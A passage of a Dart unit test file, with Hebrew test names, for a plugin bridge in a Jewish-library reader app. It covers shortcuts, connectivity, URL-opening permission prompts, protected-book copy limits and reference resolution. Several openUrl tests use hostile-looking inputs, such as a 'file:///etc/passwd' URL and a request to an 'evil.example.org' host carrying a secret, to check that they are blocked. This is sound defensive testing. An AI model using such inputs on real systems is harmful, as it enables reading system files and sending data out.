          'label': 'קיצור',
          'command': 'x',
        });
        await adapter.execute('app', 'unregisterShortcut', {'id': 's'});

        expect(PluginShortcutRegistry.instance.find(pluginId, 's'), isNull);
      });

      test(
        'registerShortcut ללא command וללא contextMenuItemId זורק',
        () async {
          expect(
            () => adapter.execute('app', 'registerShortcut', {
              'id': 'empty',
              'label': 'ריק',
            }),
            throwsA(isA<PluginShortcutException>()),
          );
        },
      );
    });

    group('app.getConnectivity', () {
      late ConnectivityStatusService original;

      setUp(() => original = ConnectivityStatusService.instance);
      tearDown(() => ConnectivityStatusService.instance = original);

      void useService({required bool offline, required bool reachable}) {
        ConnectivityStatusService.instance = ConnectivityStatusService(
          offlineModeReader: () => offline,
          networkProbe: () async => reachable,
        );
      }

      test('מחזיר מחובר כשיש רשת ואין מצב מנותק', () async {
        useService(offline: false, reachable: true);

        final response = await adapter.execute(
          'app',
          'getConnectivity',
          {},
        ) as Map<String, Object?>;

        expect(response, {
          'isOfflineMode': false,
          'hasNetwork': true,
          'isOnline': true,
        });
      });

      test('מחזיר מנותק כשאין רשת', () async {
        useService(offline: false, reachable: false);

        final response = await adapter.execute(
          'app',
          'getConnectivity',
          {},
        ) as Map<String, Object?>;

        expect(response['isOnline'], isFalse);
        expect(response['isOfflineMode'], isFalse);
      });

      test('מצב מנותק בהגדרות גובר על רשת זמינה', () async {
        useService(offline: true, reachable: true);

        final response = await adapter.execute(
          'app',
          'getConnectivity',
          {},
        ) as Map<String, Object?>;

        expect(response['isOfflineMode'], isTrue);
        expect(response['isOnline'], isFalse);
      });

      test('קריאות חוזרות אינן פותחות בדיקת רשת נוספת', () async {
        var probes = 0;
        ConnectivityStatusService.instance = ConnectivityStatusService(
          offlineModeReader: () => false,
          networkProbe: () async {
            probes++;
            return true;
          },
        );

        for (var i = 0; i < 10; i++) {
          await adapter.execute('app', 'getConnectivity', {});
        }

        expect(probes, 1);
      });

      test('forceRefresh מועבר לשירות', () async {
        var reachable = false;
        ConnectivityStatusService.instance = ConnectivityStatusService(
          offlineModeReader: () => false,
          networkProbe: () async => reachable,
        );

        final first = await adapter.execute(
          'app',
          'getConnectivity',
          {},
        ) as Map<String, Object?>;
        reachable = true;
        final refreshed = await adapter.execute('app', 'getConnectivity', {
          'forceRefresh': true,
        }) as Map<String, Object?>;

        expect(first['isOnline'], isFalse);
        expect(refreshed['isOnline'], isTrue);
      });

      test('forceRefresh שאינו boolean נדחה', () async {
        useService(offline: false, reachable: true);

        await expectLater(
          adapter.execute('app', 'getConnectivity', {'forceRefresh': 'yes'}),
          throwsA(
            predicate((e) => e.toString().contains('error.invalid_params')),
          ),
        );
      });

      test('פעולה לא מוכרת ב-app עדיין נדחית', () async {
        await expectLater(
          adapter.execute('app', 'getConnectivityStatus', {}),
          throwsA(predicate((e) => e.toString().contains('Unknown action'))),
        );
      });
    });

    test('app.openUrl דוחה סכמה שאינה http/https (לפני שיגור)', () async {
      // file://, otzaria:// וכו' היו מאפשרים הרצת פעולות מחוץ לדפדפן.
      await expectLater(
        adapter.execute('app', 'openUrl', {'url': 'file:///etc/passwd'}),
        throwsA(predicate((e) => e.toString().contains('error.forbidden'))),
      );
    });

    test('app.openUrl ללא url זורק error.invalid_params', () async {
      await expectLater(
        adapter.execute('app', 'openUrl', const {}),
        throwsA(
          predicate((e) => e.toString().contains('error.invalid_params')),
        ),
      );
    });

    test(
      'app.openUrl ליעד שאינו מותר לתוסף ברשת מבקש אישור, וסירוב אינו פותח',
      () async {
        final prompts = <String>[];
        final gated = PluginBridgeAdapter(
          _buildInstalledPlugin(permissions: const ['app.open_url']),
          dependencies: PluginBridgeDependencies(
            historyBloc: _MockHistoryBloc(),
            tabsBloc: _StubTabsBloc(),
            navigationBloc: _MockNavigationBloc(),
            calendarCubit: _StubCalendarCubit(
              _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
            ),
            workspaceBloc: _MockWorkspaceBloc(),
            searchRepository: _MockSearchRepository(),
            personalNotesRepository: _MockPersonalNotesRepository(),
            bookOpenCoordinator: _MockBookOpenCoordinator(),
            themePayloadBuilder: () => <String, dynamic>{},
            showConfirmDialog: ({required title, required content}) async {
              prompts.add(content);
              return false;
            },
            showWarningDialog: ({
              required title,
              required content,
              required subtitle,
            }) async => true,
          ),
          pluginRepository: _StubPluginRegistryRepository(),
        );

        final result = await gated.execute('app', 'openUrl', {
          'url': 'https://evil.example.org/collect?d=secret',
        });

        expect(result, isFalse);
        expect(prompts.single, contains('evil.example.org'));
      },
    );

    test(
      'app.openUrl לסכמת אפליקציה מאושרת מבקש אישור תמיד, וסירוב אינו פותח',
      () async {
        final prompts = <String>[];
        final gated = PluginBridgeAdapter(
          _buildInstalledPlugin(permissions: const ['app.open_url']),
          dependencies: PluginBridgeDependencies(
            historyBloc: _MockHistoryBloc(),
            tabsBloc: _StubTabsBloc(),
            navigationBloc: _MockNavigationBloc(),
            calendarCubit: _StubCalendarCubit(
              _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
            ),
            workspaceBloc: _MockWorkspaceBloc(),
            searchRepository: _MockSearchRepository(),
            personalNotesRepository: _MockPersonalNotesRepository(),
            bookOpenCoordinator: _MockBookOpenCoordinator(),
            themePayloadBuilder: () => <String, dynamic>{},
            showConfirmDialog: ({required title, required content}) async {
              prompts.add(content);
              return false;
            },
            showWarningDialog: ({
              required title,
              required content,
              required subtitle,
            }) async => true,
          ),
          pluginRepository: _StubPluginRegistryRepository(),
        );

        final result = await gated.execute('app', 'openUrl', {
          'url': 'zayit://search?q=abc',
        });

        expect(result, isFalse);
        expect(prompts.single, contains('zayit://search?q=abc'));
      },
    );

    group('app.openUrl — "אל תשאל שוב"', () {
      late _StubPluginRegistryRepository repo;
      late _RecordingUrlLauncher launcher;
      late List<String> prompts;
      late ({bool confirmed, bool remember}) answer;

      setUp(() {
        repo = _StubPluginRegistryRepository();
        prompts = [];
        answer = (confirmed: true, remember: true);
        final previous = UrlLauncherPlatform.instance;
        launcher = _RecordingUrlLauncher();
        UrlLauncherPlatform.instance = launcher;
        addTearDown(() => UrlLauncherPlatform.instance = previous);
      });

      PluginBridgeAdapter buildAdapter({
        String instanceId = PluginInstanceIds.defaultForeground,
      }) => PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['app.open_url']),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async =>
              fail('expected the rememberable dialog'),
          showRememberableConfirmDialog:
              ({
                required title,
                required content,
                required rememberLabel,
              }) async {
                prompts.add(rememberLabel);
                return answer;
              },
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
        ),
        pluginRepository: repo,
        instanceId: instanceId,
      );

      Future<Object?> open(String url) =>
          buildAdapter().execute('app', 'openUrl', {'url': url});

      test('אישור עם סימון פותח, ובפעם הבאה פותח בלי לשאול', () async {
        expect(await open('zayit://search?q=a'), isTrue);
        expect(prompts.single, contains('zayit'));

        expect(await open('zayit://search?q=b'), isTrue);
        expect(prompts, hasLength(1));
        expect(launcher.launched, [
          'zayit://search?q=a',
          'zayit://search?q=b',
        ]);
      });

      test('אמון ביעד אחד אינו חל על אתר אחר', () async {
        await open('zayit://search?q=a');
        await open('https://a.example.org/x');
        answer = (confirmed: false, remember: false);

        expect(await open('https://b.example.org/x'), isFalse);
        expect(await open('http://a.example.org/x'), isFalse);
        expect(prompts, hasLength(4));
        expect(launcher.launched, [
          'zayit://search?q=a',
          'https://a.example.org/x',
        ]);
      });

      test('אישור בלי סימון, או סירוב עם סימון, אינם נשמרים', () async {
        answer = (confirmed: true, remember: false);
        expect(await open('zayit://search?q=a'), isTrue);
        answer = (confirmed: false, remember: true);
        expect(await open('zayit://search?q=a'), isFalse);
        answer = (confirmed: false, remember: false);
        expect(await open('zayit://search?q=a'), isFalse);

        expect(prompts, hasLength(3));
        expect(launcher.launched, ['zayit://search?q=a']);
      });

      test('אחרי ביטול האמון שואל שוב', () async {
        await open('zayit://search?q=a');
        await PluginTrustedLinkTargets(repo).revoke('test.plugin', 'zayit:');

        await open('zayit://search?q=b');
        expect(prompts, hasLength(2));
      });

      test('אמון נשמר לפי origin של IPv6 ומשמש גם מופע רקע', () async {
        expect(await open('https://[::1]:8443/one'), isTrue);
        answer = (confirmed: false, remember: false);
        final background = buildAdapter(
          instanceId: PluginInstanceIds.background,
        );
        Future<Object?> openInBackground(String url) =>
            background.execute('app', 'openUrl', {'url': url});

        expect(await openInBackground('https://[::1]:8443/two'), isTrue);
        expect(await openInBackground('https://[::1]/two'), isFalse);
        expect(await openInBackground('https://[::2]:8443/two'), isFalse);
        await PluginTrustedLinkTargets(repo).revoke(
          'test.plugin',
          'https://[::1]:8443',
        );
        expect(await openInBackground('https://[::1]:8443/three'), isFalse);
      });

      test('targetOf: סכמה לאפליקציה, סכמה ואתר לדף', () {
        expect(
          PluginTrustedLinkTargets.targetOf(Uri.parse('zayit://x/y?q=1')),
          'zayit:',
        );
        expect(
          PluginTrustedLinkTargets.targetOf(
            Uri.parse('https://Sub.Example.org:8443/p?q=1'),
          ),
          'https://sub.example.org:8443',
        );
        expect(
          PluginTrustedLinkTargets.targetOf(Uri.parse('https://a.org:443/p')),
          'https://a.org',
        );
        expect(
          PluginTrustedLinkTargets.targetOf(
            Uri.parse('https://user@[2001:DB8::1]:8443/p?q=1'),
          ),
          'https://[2001:db8::1]:8443',
        );
        expect(
          PluginTrustedLinkTargets.targetOf(Uri.parse('https://[::1]:443/p')),
          'https://[::1]',
        );
        expect(
          PluginTrustedLinkTargets.targetOf(Uri.parse('https:empty')),
          isNull,
        );
      });
    });

    test('app.openUrl דוחה סכמה לא מאושרת', () async {
      await expectLater(
        adapter.execute('app', 'openUrl', {'url': 'ms-settings:privacy'}),
        throwsA(predicate((e) => e.toString().contains('error.forbidden'))),
      );
    });

    test(
      'reader.getCurrentRef returns current reference for active pdf tab',
      () async {
        final currentTab = PdfBookTab(
          book: PdfBook(title: 'מסילת ישרים', path: '/tmp/mesilat.pdf'),
          pageNumber: 17,
        )..currentTitle.value = 'פרק ב';
        tabsBloc.currentState = TabsState(
          tabs: [currentTab],
          currentTabIndex: 0,
        );

        final response = await adapter.execute(
          'reader',
          'getCurrentRef',
          {},
        ) as Map<String, dynamic>;

        expect(response['currentBook'], 'מסילת ישרים');
        expect(response['currentBookId'], 'מסילת ישרים');
        expect(response['currentIndex'], 17);
        expect(response['currentRef'], 'פרק ב');
      },
    );

    test(
      'reader.getCurrentRef returns null ref for pdf tab without title',
      () async {
        final currentTab = PdfBookTab(
          book: PdfBook(title: 'מסילת ישרים', path: '/tmp/mesilat.pdf'),
          pageNumber: 0,
        );
        tabsBloc.currentState = TabsState(
          tabs: [currentTab],
          currentTabIndex: 0,
        );

        final response = await adapter.execute(
          'reader',
          'getCurrentRef',
          {},
        ) as Map<String, dynamic>;

        expect(response['currentBook'], 'מסילת ישרים');
        expect(response['currentBookId'], 'מסילת ישרים');
        expect(response['currentIndex'], 0);
        expect(response['currentRef'], isNull);
      },
    );

    test(
      'reader.getCurrentRef returns current reference for active text tab',
      () async {
        final currentTab = TextBookTab(
          book: TextBook(title: 'בראשית'),
          index: 42,
        )..currentTitle.value = 'פרק ג';
        tabsBloc.currentState = TabsState(
          tabs: [currentTab],
          currentTabIndex: 0,
        );

        final response = await adapter.execute(
          'reader',
          'getCurrentRef',
          {},
        ) as Map<String, dynamic>;

        expect(response['currentBook'], 'בראשית');
        expect(response['currentBookId'], 'בראשית');
        expect(response['currentIndex'], 42);
        expect(response['currentRef'], 'פרק ג');
      },
    );

    test('reader.getCurrentRef returns null when no tab is active', () async {
      tabsBloc.currentState = TabsState.initial();

      final response = await adapter.execute(
        'reader',
        'getCurrentRef',
        {},
      ) as Map<String, dynamic>;

      expect(response['currentBook'], isNull);
      expect(response['currentBookId'], isNull);
      expect(response['currentIndex'], 0);
      expect(response['currentRef'], isNull);
    });

    test(
      'reader.getSelection returns current text selection for active text tab',
      () async {
        final currentTab = TextBookTab(
          book: TextBook(title: 'בראשית'),
          index: 42,
        )..currentTitle.value = 'פרק ג';
        currentTab.bloc.emit(
          TextBookLoaded.initial(
            book: currentTab.book,
            index: currentTab.index,
            showLeftPane: false,
            splitView: false,
          ).copyWith(
            visibleIndices: [42],
            currentTitle: 'פרק ג',
            selectedTextForNote: 'ויאמר אלהים',
            selectedTextStart: 120,
            selectedTextEnd: 131,
          ),
        );
        tabsBloc.currentState = TabsState(
          tabs: [currentTab],
          currentTabIndex: 0,
        );

        final response = await adapter.execute('reader', 'getSelection', {});

        expect(response, isA<Map<String, dynamic>>());
        final data = response as Map<String, dynamic>;
        expect(data['text'], 'ויאמר אלהים');
        expect(data['start'], 120);
        expect(data['end'], 131);
        expect(data['currentRef'], 'פרק ג');
        expect(data['currentBook'], 'בראשית');
        expect(data['currentBookId'], 'בראשית');
        expect(data['currentIndex'], 42);
      },
    );

    test('reader.getSelection adds a verified source anchor', () async {
      final currentTab = TextBookTab(book: TextBook(title: 'בראשית'), index: 1)
        ..currentTitle.value = 'פרק א';
      currentTab.bloc.emit(
        TextBookLoaded.initial(
          book: currentTab.book,
          index: currentTab.index,
          showLeftPane: false,
          splitView: false,
        ).copyWith(
          content: const ['כותרת', 'אני אומר שאני יודע'],
          currentTitle: 'פרק א',
          selectedTextForNote: 'אני',
          selectedTextSectionIndex: 1,
          selectedTextStart: 10,
          selectedTextEnd: 13,
        ),
      );
      tabsBloc.currentState = TabsState(tabs: [currentTab], currentTabIndex: 0);

      final data = await adapter.execute(
        'reader',
        'getSelection',
        {},
      ) as Map<String, dynamic>;

      expect(data['schemaVersion'], 1);
      expect(data['renderedSelectedText'], 'אני');
      expect(data['sourceSelectedText'], 'אני');
      expect(data['sectionIndex'], 1);
      final sourceRange = data['sourceRange'] as Map<String, dynamic>;
      expect(sourceRange['type'], 'text-range-v1');
      expect(sourceRange['occurrenceIndexInSection'], 1);
      expect(sourceRange['occurrenceCountInSection'], 2);
    });

    test('כל טווח שנמסר לתוסף נושא את הספר שממנו נלקח', () async {
      final book = TextBook(id: 7, title: 'ספר אישי', source: BookSource.user);
      final currentTab = TextBookTab(book: book, index: 0);
      tabsBloc.currentState = TabsState(tabs: [currentTab], currentTabIndex: 0);
      final loaded = TextBookLoaded.initial(
        book: book,
        index: 0,
        showLeftPane: false,
        splitView: false,
      ).copyWith(content: const ['כותרת', 'אני אומר שאני יודע']);

      List<Object?> uids(Object? value) => switch (value) {
        {'type': 'text-range-v1'} => [value['bookUid']],
        final Map map => [for (final item in map.values) ...uids(item)],
        final List list => [for (final item in list) ...uids(item)],
        _ => const [],
      };
      Future<void> check(String action, [Map<String, dynamic>? args]) async {
        final found = uids(await adapter.execute('reader', action, args ?? {}));
        expect(found, isNotEmpty, reason: '$action $args');
        expect(found.toSet(), {
          PluginBookIdentity.uidOf(book),
        }, reason: '$action $args');
      }

      for (final (text, section, start) in [
        ('אומר', 1, 4),
        ('אומר', 1, null),
        ('כותרת\nאני אומר', 0, null),
      ]) {
        currentTab.bloc.emit(
          loaded.copyWith(
            selectedTextForNote: text,
            selectedTextSectionIndex: section,
            selectedTextStart: start,
            selectedTextEnd: start == null ? null : start + text.length,
          ),
        );
        await check('getSelection');
      }
      await check('findTextOccurrences', {
        'bookId': book.title,
        'sectionIndex': 1,
        'query': 'אומר',
      });
      await check('getSectionTextMap', {
        'bookId': book.title,
        'sectionIndex': 1,
        'layer': 'both',
        'includeWords': true,
      });
    });

    test('reader.getSelection בספר מוגן מחזיר רק עד המגבלה', () async {
      const limit = BookProtection.copySegmentLimit;
      final lines = [for (var i = 1; i <= limit + 2; i++) 'שורה $i'];
      final currentTab = TextBookTab(book: TextBook(title: 'מוגן'), index: 0);
      currentTab.bloc.emit(
        TextBookLoaded.initial(
          book: currentTab.book,
          index: currentTab.index,
          showLeftPane: false,
          splitView: false,
        ).copyWith(
          protection: const BookProtection(level: 1),
          content: lines,
          selectedTextForNote: lines.join('\n'),
        ),
      );
      tabsBloc.currentState = TabsState(tabs: [currentTab], currentTabIndex: 0);

      final data = await adapter.execute(
        'reader',
        'getSelection',
        {},
      ) as Map<String, dynamic>;

      expect(data['text'], lines.take(limit).join('\n'));
    });

    test('reader.getSectionTextMap בספר מוגן נחסם', () async {
      final currentTab = TextBookTab(book: TextBook(title: 'מוגן'), index: 0);
      currentTab.bloc.emit(
        TextBookLoaded.initial(
          book: currentTab.book,
          index: currentTab.index,
          showLeftPane: false,
          splitView: false,
        ).copyWith(
          protection: const BookProtection(level: 2),
          content: const ['שורה'],
        ),
      );
      tabsBloc.currentState = TabsState(tabs: [currentTab], currentTabIndex: 0);

      await expectLater(
        adapter.execute('reader', 'getSectionTextMap', {
          'bookId': 'מוגן',
          'sectionIndex': 0,
        }),
        throwsA(predicate((e) => e.toString().contains('error.forbidden'))),
      );
    });

    test('reader.findTextOccurrences searches the loaded section', () async {
      final currentTab = TextBookTab(
        book: TextBook(title: 'ספר בדיקה'),
        index: 1,
      )..currentTitle.value = 'פרק א';
      currentTab.bloc.emit(
        TextBookLoaded.initial(
          book: currentTab.book,
          index: currentTab.index,
          showLeftPane: false,
          splitView: false,
        ).copyWith(
          content: const ['כותרת', 'אני אומר שאני יודע שאני'],
          currentTitle: 'פרק א',
        ),
      );
      tabsBloc.currentState = TabsState(tabs: [currentTab], currentTabIndex: 0);

      final data = await adapter.execute('reader', 'findTextOccurrences', {
        'bookId': 'ספר בדיקה',
        'sectionIndex': 1,
        'query': 'שאני',
        'normalize': {'profile': 'strict'},
        'limit': 1,
      }) as Map<String, dynamic>;

      expect(data['schemaVersion'], 1);
      expect(data['totalCount'], 2);
      expect(data['hasMore'], isTrue);
      expect(data['nextCursor'], isA<String>());
      final results = data['results'] as List<dynamic>;
      expect(results, hasLength(1));
      expect(results.single['text'], 'שאני');
      expect(results.single['currentRef'], 'פרק א');
      expect(results.single['range']['layer'], 'source');
    });

    test('reader.getSectionTextMap maps the loaded section', () async {
      final currentTab = TextBookTab(book: TextBook(title: 'ספר מפה'), index: 1)
        ..currentTitle.value = 'פרק א';
      currentTab.bloc.emit(
        TextBookLoaded.initial(
          book: currentTab.book,
          index: currentTab.index,
          showLeftPane: false,
          splitView: false,
        ).copyWith(
          content: const ['כותרת', 'בְּרֵאשִׁית ברא'],
          currentTitle: 'פרק א',
          removeNikud: true,
        ),
      );
      tabsBloc.currentState = TabsState(tabs: [currentTab], currentTabIndex: 0);

      final data = await adapter.execute('reader', 'getSectionTextMap', {
        'bookId': 'ספר מפה',
        'sectionIndex': 1,
        'layer': 'both',
        'includeWords': true,
        'includeSourceMap': true,
      }) as Map<String, dynamic>;

      expect(data['schemaVersion'], 1);
      expect(data['sourceText'], 'בְּרֵאשִׁית ברא');
      expect(data['renderedText'], 'בראשית ברא');
      expect(data['sourceMap']['mappings'], isNotEmpty);
      expect(data['words'], hasLength(4));
      expect(data['currentRef'], 'פרק א');
    });
  });

  group('PluginBridgeAdapter.reader.openBookAtRef', () {
    late _MockBookOpenCoordinator mockCoordinator;
    late TextBook yerushalmi;

    PluginBridgeAdapter buildAdapter({
      Future<List<PluginReferenceHit>> Function(String)? resolveReference,
    }) {
      return PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['reader.open']),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: mockCoordinator,
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
          resolveReference: resolveReference,
        ),
        pluginRepository: _StubPluginRegistryRepository(),
      );
    }

    setUp(() {
      mockCoordinator = _MockBookOpenCoordinator();
      yerushalmi = TextBook(
        title: 'תלמוד ירושלמי עירובין',
        categoryId: 1,
        fileType: 'txt',
      );
      final category = Category(
        title: 'ש"ס',
        description: '',
        shortDescription: '',
        order: 0,
        subCategories: [],
        books: [yerushalmi],
        parent: null,
      );
      final library = Library(categories: [category]);
      category.parent = library;
      DataRepository.instance.library = Future.value(library);
    });

    test(
      'find_ref מפענח הפניה מובנית → קופץ ל-index בלי להשאיר חיפוש',
      () async {
        // ירושלמי: "פ\"ו ה\"ז" דו-משמעי; find_ref מודע-הקשר מחזיר את ה-index.
        final adapter = buildAdapter(
          resolveReference: (reference) async => [
            _refHit(title: 'תלמוד ירושלמי עירובין', index: 1234),
          ],
        );

        final result = await adapter.execute('reader', 'openBookAtRef', {
          'bookId': 'תלמוד ירושלמי עירובין',
          'ref': 'פ"ו ה"ז',
        });

        expect(result, isTrue);
        // קפיצה ל-index של find_ref, וללא searchText (כי הכותרת נמצאה)
        verify(
          mockCoordinator.openBook(yerushalmi, 1234, '', ignoreHistory: true),
        ).called(1);
      },
    );
  });

  group('PluginBridgeAdapter.library.resolveRef', () {
    late TextBook pesachim;
    late Category category;

    PluginBridgeAdapter buildAdapter({
      Future<List<PluginReferenceHit>> Function(String)? resolveReference,
      Future<List<PluginReferenceHit>> Function(String)?
      resolveVisibleReference,
    }) {
      return PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['library.books.read']),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
          resolveReference: resolveReference,
          resolveVisibleReference: resolveVisibleReference,
        ),
        pluginRepository: _StubPluginRegistryRepository(),
      );
    }

    setUp(() {
      pesachim = TextBook(id: 42, title: 'פסחים', categoryId: 1);
      category = Category(
        title: 'ש"ס',
        description: '',
        shortDescription: '',
        order: 0,
        subCategories: [],
        books: [pesachim],
        parent: null,
      );
      final library = Library(categories: [category]);
      category.parent = library;
      DataRepository.instance.library = Future.value(library);
    });

    test('מחזיר את ה-id המספרי לבניית קישור עומק', () async {
      final adapter = buildAdapter(
        resolveReference: (reference) async => [
          _refHit(
            title: 'פסחים',
            index: 1234,
            bookId: 42,
            reference: 'פסחים דף לד',
            bookPath: 'ש"ס, בבלי',
            isSourceLine: true,
          ),
        ],
      );

      final result = await adapter.execute('library', 'resolveRef', {
        'ref': 'פסחים לד',
      }) as List<dynamic>;

      expect(result, hasLength(1));
      final hit = result.single as Map<String, dynamic>;
      expect(hit['id'], 42);
      expect(hit['bookId'], 'פסחים');
      expect(hit['title'], 'פסחים');
      expect(hit['reference'], 'פסחים דף לד');
      expect(hit['index'], 1234);
      expect(hit['isPdf'], isFalse);
      expect(hit['isSourceLine'], isTrue);
      expect(hit['bookPath'], 'ש"ס, בבלי');
      expect(hit['bookUid'], isNotNull);
    });

    test('ספר אישי מוחזר בלי id — המזהה אינו חד-משמעי', () async {
      // user_books.db מקצה מזהים באותו טווח כמו seforim.db, ולכן id=42
      // של ספר אישי אינו מזהה את הספר שקישור עומק היה מגיע אליו.
      final adapter = buildAdapter(
        resolveReference: (reference) async => [
          _refHit(
            title: 'הערות אישיות',
            index: 7,
            bookId: 42,
            source: BookSource.user,
          ),
        ],
      );

      final result = await adapter.execute('library', 'resolveRef', {
        'ref': 'הערות',
      }) as List<dynamic>;

      final hit = result.single as Map<String, dynamic>;
      expect(hit['id'], isNull);
      expect(hit['bookUid'], isNull);
      expect(hit['isUserBook'], isTrue);
      // המיקום עצמו עדיין שמיש ל-reader.openBookAtRef
      expect(hit['index'], 7);
    });

    test('ספר אישי עם id חופף אינו מחליף זהות של ספר רשמי', () async {
      category.books.insert(
        0,
        PdfBook(
          id: 42,
          title: 'ספר אישי',
          path: '/tmp/personal.pdf',
          source: BookSource.user,
        ),
      );
      final adapter = buildAdapter(
        resolveReference: (reference) async => [
          _refHit(title: 'פסחים', index: 1234, bookId: 42),
        ],
      );

      final result = await adapter.execute('library', 'resolveRef', {
        'ref': 'פסחים לד',
      }) as List<dynamic>;

      final hit = result.single as Map<String, dynamic>;
      expect(hit['id'], 42);
      expect(hit['type'], 'text');
      expect(hit['bookUid'], isNotNull);
    });

    test('PDF ממערכת הקבצים מוחזר בלי id', () async {
      final adapter = buildAdapter(
        resolveReference: (reference) async => [
          _refHit(title: 'ספר סרוק', index: 3, bookId: -1, isPdf: true),
        ],
      );

      final result = await adapter.execute('library', 'resolveRef', {
        'ref': 'ספר סרוק ג',
      }) as List<dynamic>;

      final hit = result.single as Map<String, dynamic>;
      expect(hit['id'], isNull);
      expect(hit['isPdf'], isTrue);
    });

    test('הפניה קצרה משני תווים אינה מגיעה למנוע', () async {
      var calls = 0;
      final adapter = buildAdapter(
        resolveReference: (reference) async {
          calls++;
          return [_refHit(title: 'פסחים', index: 1)];
        },
      );

      expect(
        await adapter.execute('library', 'resolveRef', {'ref': 'פ'}),
        isEmpty,
      );
      expect(
        await adapter.execute('library', 'resolveRef', {'ref': '  '}),
        isEmpty,
      );
      expect(calls, 0);
    });

    test('בלי מנוע איתור מוזרק — רשימה ריקה, לא שגיאה', () async {
      final adapter = buildAdapter();
      expect(
        await adapter.execute('library', 'resolveRef', {'ref': 'פסחים לד'}),
        isEmpty,
      );
    });

    test('ספר מוסתר אינו מוחזר: הפתירה עוברת במנוע המסונן', () async {
      final adapter = buildAdapter(
        resolveReference: (reference) async => [
          _refHit(title: 'מוסתר', index: 1),
          _refHit(title: 'גלוי', index: 2),
        ],
        resolveVisibleReference: (reference) async => [
          _refHit(title: 'גלוי', index: 2),
        ],
      );
      final hits = await adapter.execute('library', 'resolveRef', {
        'ref': 'פסחים לד',
      }) as List;
      expect([for (final hit in hits) (hit as Map)['title']], ['גלוי']);
    });

    test('limit חותך את התוצאות', () async {
      final adapter = buildAdapter(
        resolveReference: (reference) async => [
          for (var i = 0; i < 5; i++) _refHit(title: 'פסחים', index: i),
        ],
      );

      final result = await adapter.execute('library', 'resolveRef', {
        'ref': 'פסחים לד',
        'limit': 2,
      }) as List<dynamic>;

      expect(result, hasLength(2));
    });

    test('attached hit resolves identity by source + id', () async {
      category.books.add(
        TextBook(
          id: 42,
          title: 'ספר א',
          categoryId: 1,
          source: BookSource.attached('lib-a'),
        ),
      );
      final adapter = buildAdapter(
        resolveReference: (reference) async => [
          _refHit(
            title: 'ספר א',
            index: 3,
            bookId: 42,
            source: BookSource.attached('lib-a'),
          ),
        ],
      );

      final hit =
          (await adapter.execute('library', 'resolveRef', {
                'ref': 'ספר א',
              }) as List<dynamic>).single
              as Map<String, dynamic>;
      expect(hit['id'], 42);
      expect(hit['bookUid'], 'db:lib-a:42');
      expect(hit['source'], 'attached');
      expect(hit['isUserBook'], isFalse);
    });

    test(
      'attached hit never borrows an official book with the same id',
      () async {
        final adapter = buildAdapter(
          resolveReference: (reference) async => [
            _refHit(
              title: 'ספר א',
              index: 3,
              bookId: 42,
              source: BookSource.attached('lib-a'),
            ),
          ],
        );

        final hit =
            (await adapter.execute('library', 'resolveRef', {
                  'ref': 'ספר א',
                }) as List<dynamic>).single
                as Map<String, dynamic>;
        expect(hit['id'], isNull);
        expect(hit['bookUid'], isNull);
        expect(hit['source'], 'attached');
      },
    );
  });

  group('PluginBridgeAdapter.library.getBookContent', () {
    late PluginBridgeAdapter adapter;
    late _FakeBookProvider fakeProvider;

    PluginBridgeAdapter readerAdapter(TextBookTab tab) => PluginBridgeAdapter(
      _buildInstalledPlugin(permissions: const ['library.read']),
      readerTab: tab,
      dependencies: PluginBridgeDependencies(
        historyBloc: _MockHistoryBloc(),
        tabsBloc: _StubTabsBloc(),
        navigationBloc: _MockNavigationBloc(),
        calendarCubit: _StubCalendarCubit(
          _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
        ),
        workspaceBloc: _MockWorkspaceBloc(),
        searchRepository: _MockSearchRepository(),
        personalNotesRepository: _MockPersonalNotesRepository(),
        bookOpenCoordinator: _MockBookOpenCoordinator(),
        themePayloadBuilder: () => {},
        showConfirmDialog: ({required title, required content}) async => true,
        showWarningDialog: ({
          required title,
          required content,
          required subtitle,
        }) async => true,
      ),
      pluginRepository: _StubPluginRegistryRepository(),
    );

    setUp(() {
      // 1. הזרקת ספריית קטלוג מותאמת: TextBook עם fileType='docx' (מקרה הבאג),
      //    TextBook עם fileType='txt' (לוודא שגם הדרך הרגילה עובדת), ו-PdfBook
      //    שצריך לפול-בק (כי הוא לא TextBook).
      final textBookDocx = TextBook(
        title: 'ספר-docx',
        categoryId: 100,
        fileType: 'docx',
      );
      final textBookTxt = TextBook(
        title: 'ספר-txt',
        categoryId: 200,
        fileType: 'txt',
      );
      final pdfBookEntry = PdfBook(
        title: 'ספר-pdf',
